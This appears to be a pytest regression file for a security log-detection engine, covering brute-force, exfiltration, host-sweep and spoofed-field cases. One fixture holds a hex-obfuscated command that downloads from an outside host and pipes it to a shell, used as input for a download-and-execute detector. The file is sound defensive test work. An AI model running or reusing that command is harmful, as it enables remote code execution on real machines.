"""Regression tests for gaps closed on 25 December 2026."""
import json

import pytest

import test_harness as engine


def alerts_for(tmp_path, name, lines):
    path = tmp_path / name
    path.write_text('\n'.join(lines) + '\n', encoding='utf-8')
    return engine.evaluate_rules(engine.parse_log(str(path)))


def kinds(alerts):
    return {a['detection_type'] for a in alerts}


def syslog(day, second, text):
    return f'Dec {day:2d} 09:00:{second:02d} lab sshd[{day * 100 + second}]: {text}'


def test_username_cannot_fake_the_source_address(tmp_path):
    line = 'Failed password for invalid user x from 10.9.9.9 port 1 from 45.33.32.156 port 5000 ssh2'
    alerts = alerts_for(tmp_path, 'auth.log', [syslog(1, i, line) for i in range(8)])
    assert {a['source_ip'] for a in alerts} == {'45.33.32.156'}


@pytest.mark.parametrize('stamp', ['12/25/2026 09:00:{:02d}', '25/12/2026 09:00:{:02d}', '01/02/2026 09:00:{:02d}', ''])
def test_any_date_format_still_finds_brute_force(tmp_path, stamp):
    rows = ['timestamp,src_ip,username,action']
    rows += [f'{stamp.format(i)},45.33.32.156,root,login failed' for i in range(20)]
    assert 'login_brute_force' in kinds(alerts_for(tmp_path, 'a.csv', rows))


def test_occasional_typos_over_weeks_stay_quiet(tmp_path):
    lines = [syslog(d, 0, 'Failed password for ana from 10.0.0.5 port 5 ssh2') for d in (1, 6, 11, 16, 21)]
    assert not alerts_for(tmp_path, 'auth.log', lines)


def test_suricata_flow_upload_is_counted(tmp_path):
    flow = json.dumps({'timestamp': '2026-12-01T09:00:00+0000', 'event_type': 'flow', 'src_ip': '10.0.0.5',
                       'dest_ip': '45.33.32.156', 'flow': {'bytes_toserver': 900_000_000}})
    assert 'data_exfiltration' in kinds(alerts_for(tmp_path, 'eve.json', [flow]))


@pytest.mark.parametrize('port,expected', [(445, True), (443, False)])
def test_one_port_on_many_computers(tmp_path, port, expected):
    lines = [json.dumps({'ts': 1_800_000_000 + i, 'id.orig_h': '10.0.0.5', 'id.resp_h': f'10.0.1.{i}',
                         'id.resp_p': port, 'pcap_event': 'syn'}) for i in range(60)]
    assert ('host_sweep' in kinds(alerts_for(tmp_path, 'c.json', lines))) is expected


def test_hex_hidden_command(tmp_path):
    line = r"2026-12-23T10:00:00Z 10.0.0.4 $(printf '\x63\x75\x72\x6c') http://1.2.3.4/x | $(printf '\x73\x68')"
    assert 'download_execute' in kinds(alerts_for(tmp_path, 'h.txt', [line]))


def test_safe_tag_on_own_machine_does_not_cover_outbound_alerts():
    alert = {'source_ip': '10.0.0.8', 'tag_ip': '45.33.32.156'}
    intel = {'10.0.0.8': {'classification': 'FALSE POSITIVE'}}
    assert engine._tags_for(alert, intel) == {}
